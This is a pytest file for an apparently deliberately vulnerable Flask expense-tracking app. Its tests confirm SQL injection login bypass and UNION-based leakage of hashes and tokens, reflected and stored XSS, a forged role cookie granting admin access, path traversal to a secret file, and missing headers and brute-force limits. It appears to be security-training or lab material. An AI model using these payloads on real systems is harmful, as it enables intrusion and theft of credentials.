import hashlib
from pathlib import Path

import pytest

from vulnerable_app.app import create_app
from vulnerable_app.db import init_db


@pytest.fixture
def vuln_client(tmp_path: Path):
    db_path = tmp_path / "vuln_test.db"
    receipts_dir = tmp_path / "receipts"
    init_db(str(db_path), str(receipts_dir))

    app = create_app(
        {
            "TESTING": True,
            "DATABASE": str(db_path),
            "RECEIPTS_DIR": str(receipts_dir),
        }
    )
    with app.test_client() as client:
        yield client, tmp_path


def _login(client, username: str, password: str):
    return client.post(
        "/login",
        data={"username": username, "password": password},
        follow_redirects=False,
    )


def test_sqli_login_bypass(vuln_client):
    """A03: SQL injection in /login bypasses authentication as admin."""
    client, _ = vuln_client
    resp = _login(client, "admin' -- ", "wrong_password")
    assert resp.status_code == 302
    assert "/dashboard" in resp.headers["Location"]

    dash = client.get("/dashboard")
    assert b"User: admin" in dash.data


def test_sqli_union_data_exfiltration(vuln_client):
    """A03: UNION SQL injection in /search leaks password hashes and API tokens from users table."""
    client, _ = vuln_client
    _login(client, "alice", "password123")

    payload = "zzz%' UNION SELECT id, username, 0, password_hash || ':' || api_token, role FROM users -- "
    resp = client.get(f"/search?q={payload}")
    assert resp.status_code == 200
    assert b"adm-live-secret-token-9981" in resp.data


def test_reflected_xss_in_search(vuln_client):
    """A03: Unescaped query parameter in /search reflects raw <script> payload."""
    client, _ = vuln_client
    _login(client, "alice", "password123")

    xss_payload = "<script>alert(1)</script>"
    resp = client.get("/search", query_string={"q": xss_payload})
    assert resp.status_code == 200
    assert xss_payload.encode() in resp.data


def test_stored_xss_in_expense_notes(vuln_client):
    """A03: Stored XSS payload in expense notes renders unescaped on /dashboard."""
    client, _ = vuln_client
    _login(client, "alice", "password123")

    xss_payload = "<img src=x onerror=alert('stored_xss')>"
    post_resp = client.post(
        "/expenses/new",
        data={"title": "Office Supplies", "amount": "19.99", "notes": xss_payload},
        follow_redirects=True,
    )
    assert post_resp.status_code == 200
    assert xss_payload.encode() in post_resp.data


def test_idor_on_expenses_and_users_api(vuln_client):
    """A01 & A02: Employee alice can read bob's expense and admin's sensitive PII/hash."""
    client, _ = vuln_client
    _login(client, "alice", "password123")

    # Bob's expense is ID 2
    exp_resp = client.get("/api/expenses/2")
    assert exp_resp.status_code == 200
    assert exp_resp.get_json()["notes"] == "Confidential board trip - VIP"

    # Admin user is ID 1
    user_resp = client.get("/api/users/1")
    assert user_resp.status_code == 200
    data = user_resp.get_json()
    assert data["api_token"] == "adm-live-secret-token-9981"
    assert data["password_hash"] == hashlib.md5(b"Admin@2026!").hexdigest()


def test_privilege_escalation_via_role_cookie(vuln_client):
    """A01: Forging client cookie role=admin grants access to /admin/users."""
    client, _ = vuln_client
    _login(client, "alice", "password123")

    denied = client.get("/admin/users")
    assert denied.status_code == 403

    client.set_cookie("role", "admin")
    escalated = client.get("/admin/users")
    assert escalated.status_code == 200
    usernames = [u["username"] for u in escalated.get_json()]
    assert "admin" in usernames


def test_path_traversal_on_receipts(vuln_client):
    """A01: Path traversal in /receipts?file= reads files outside receipts directory."""
    client, _ = vuln_client
    _login(client, "alice", "password123")

    resp = client.get("/receipts?file=../sandbox_secret.txt")
    assert resp.status_code == 200
    assert b"INTERNAL_MASTER_KEY=acme-sandbox-secret-do-not-expose" in resp.data


def test_security_misconfiguration_and_auth_weaknesses(vuln_client):
    """A05 & A07: Missing security headers, insecure cookies, weak passwords, no brute-force limit."""
    client, _ = vuln_client
    resp = _login(client, "alice", "password123")

    # Missing security headers
    assert "Content-Security-Policy" not in resp.headers
    assert "X-Frame-Options" not in resp.headers
    assert "X-Content-Type-Options" not in resp.headers

    # Weak cookie without HttpOnly
    set_cookies = resp.headers.getlist("Set-Cookie")
    assert any("role=employee" in c and "HttpOnly" not in c for c in set_cookies)

    # Weak 2-char password accepted on registration
    reg_resp = client.post(
        "/register",
        data={"username": "weakuser", "email": "weak@acmesec.local", "password": "12"},
        follow_redirects=False,
    )
    assert reg_resp.status_code == 302

    # Unlimited failed login attempts allowed (no 429)
    for _ in range(8):
        fail = _login(client, "alice", "badpass")
        assert fail.status_code == 200
